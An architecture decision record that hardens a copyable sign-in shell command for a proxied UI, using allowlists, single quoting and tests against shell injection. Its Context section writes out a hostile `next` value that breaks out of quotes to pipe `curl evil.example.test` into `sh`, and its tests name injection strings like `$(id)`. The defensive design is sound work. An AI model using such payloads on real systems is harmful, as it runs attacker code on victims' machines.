# ADR-006: The copyable sign-in command is built from allowlists; `next` never enters it

**Status**: Proposed
**Date**: 2026-11-25
**Feature**: proxied-ui-auth

## Context

The login page, expiry banner and overlay show a one-liner the user pastes into a terminal on the workspace. Anything interpolated into it is a shell-injection vector: a phished victim who pastes it runs attacker shell on the dev workspace, which is stronger than anything the proxy sign-in protects. `encodeURIComponent` leaves `'`, `(`, `)`, `*`, `!`, `~` unescaped; a hostile `/login?next=%2Fx'%3Bcurl%20evil.example.test%7Csh%3B'` would break out of single quotes. The workspace label is user-edited and stored in `localStorage`. `window.location.origin` is not safe either: WHATWG host parsing allows `'`, `$`, backtick, `;` and `(` in a host.

## Decision

1. **Allowlist every interpolated piece, then quote anyway.**
   - Workspace label: `^[A-Za-z0-9][A-Za-z0-9._-]{0,62}$` (1 to 63 characters; the first character is alphanumeric so the label can never read as an option such as `-N` or `-F` to `work ssh`). The input rejects other input live with an inline hint; a stored value that fails the pattern is discarded on read. Unset or invalid shows the constant placeholder word `WORKSPACE_NAME`, which is not attacker-controlled. The placeholder is a bare word with no shell metacharacter (not `<workspace>`: an unquoted `<` and `>` are redirects, and in zsh a file named `workspace` in the cwd would make a pasted unreplaced command create a file and run with it as stdin), so a command pasted unreplaced fails safely with an unknown-workspace error.
   - Origin: `^https?://[A-Za-z0-9.-]+(:[0-9]{1,5})?$`. If the page origin does not match, the builder returns `null` (no command) and the UI says to open the page from its normal address. This is the only input that yields no command: `signInCommand(origin, label?)` ignores an invalid or absent label and returns the placeholder form.
   - Header path: the server's `local_token_header_hint` (ADR-001 decision 8), allowlisted `^[A-Za-z0-9._][A-Za-z0-9._/-]{0,200}$` with no `..` segment and no leading `/`, interpolated as `"$HOME/<hint>"` inside the single remote command. An absent or failing hint falls back to the default `.stapler-squad/auth/local-api-token.header` and the page says the location may differ.
   - `next` is never part of the command. It is carried only in browser URLs: `/login?next=...` and the post-exchange redirect, both validated by `safeNextPath`. After sign-in the original tab navigates to `next` on its focus re-check; the printed link lands on `/`.
2. **Nesting rule.** The command is `work ssh <label> -- <remote>`, where `<remote>` is the whole remote command passed through `shQuote(s) = "'" + s.replace(/'/g, "'\\''") + "'"` exactly once, as one unit. Pieces inside `<remote>` (origin and link) are the bare allowlisted strings and are not separately quoted: quoting a piece and then embedding it in an outer single-quoted string collapses the inner quotes (`'printf %s 'ws1''` becomes `ws1`), which is harmless only because the allowlist already excludes every metacharacter. A caller that embeds the finished command inside another quoted context (for example a wrapper building `work ssh <ws> -- '...'`) must call `shQuote` on the finished string again, never concatenate separately quoted pieces.
3. Tests: a Jest node-environment test runs `sh -n` over the generated command and a round-trip test (`printf %s <shQuote(x)>` through `sh` returns `x` exactly) for `'`, `$(id)`, backticks, newline, `;`, `"`, U+2019, fullwidth quote `U+FF07`, and a 10,000-character string. Hostile label inputs assert the builder ignores them and returns the placeholder form, hostile origins assert it returns `null`, and a label with a leading `-` (`-N`, `-F`, `--`) is rejected like any other invalid label. The nesting rule has its own test: the finished command wrapped by `shQuote` once more round-trips through `sh -c` unchanged.
4. `safeNextPath` (server and client mirror) is hardened: accept only a string starting with a single `/`; reject `//` prefix, any `\`, any control character (below 0x20 or 0x7f), a path that after up to two rounds of percent-decoding equals `/login` or starts with `/login/` or `/login?`, equals `/auth` or starts with `/auth/`, contains an encoded `%2f%2f`, `%5c` or `%0d`/`%0a`, or exceeds 2048 characters. Rejected values become `/`. Accepted-but-odd values are documented in the vector table so a later tightening is deliberate: `/login#x`, `/login%23x`, `/Login` and `/authx` are accepted (none can loop, because the login page is never entered with a `next` that points back at itself).
5. **Pasted link (phone aid).** The login page accepts a pasted sign-in link so a phone can use a link minted on another device (an in-app browser has its own cookie jar, so tapping the link in a messaging app can lose the cookie). `parseSignInLink(input, origin)` accepts only the page's own origin, path `/auth/local-login` and exactly one `code` parameter matching `^[A-Za-z0-9_-]{1,256}$`; it returns the rebuilt relative URL `/auth/local-login?code=<code>`, and the page navigates there with `assignLocation` (a GET, no `next`). The pasted string is never navigated to, stored, logged or placed in a URL or analytics event. A QR code is impossible because the link is minted on the workspace, not by the page.

## Alternatives rejected

- Escape only (no allowlist): relies on one quoting function being flawless at every call site.
- Keep `next` in the command with a charset filter: adds attack surface for a convenience the focus re-check already provides.
- Server-built command: needs an unauthenticated mint endpoint; rejected in the plan's Creative pass.

## Consequences

A label with spaces or other characters is refused (workspace names with those characters need a rename or a manual command). The post-exchange landing is `/` when the link is opened in a different tab than the login tab.
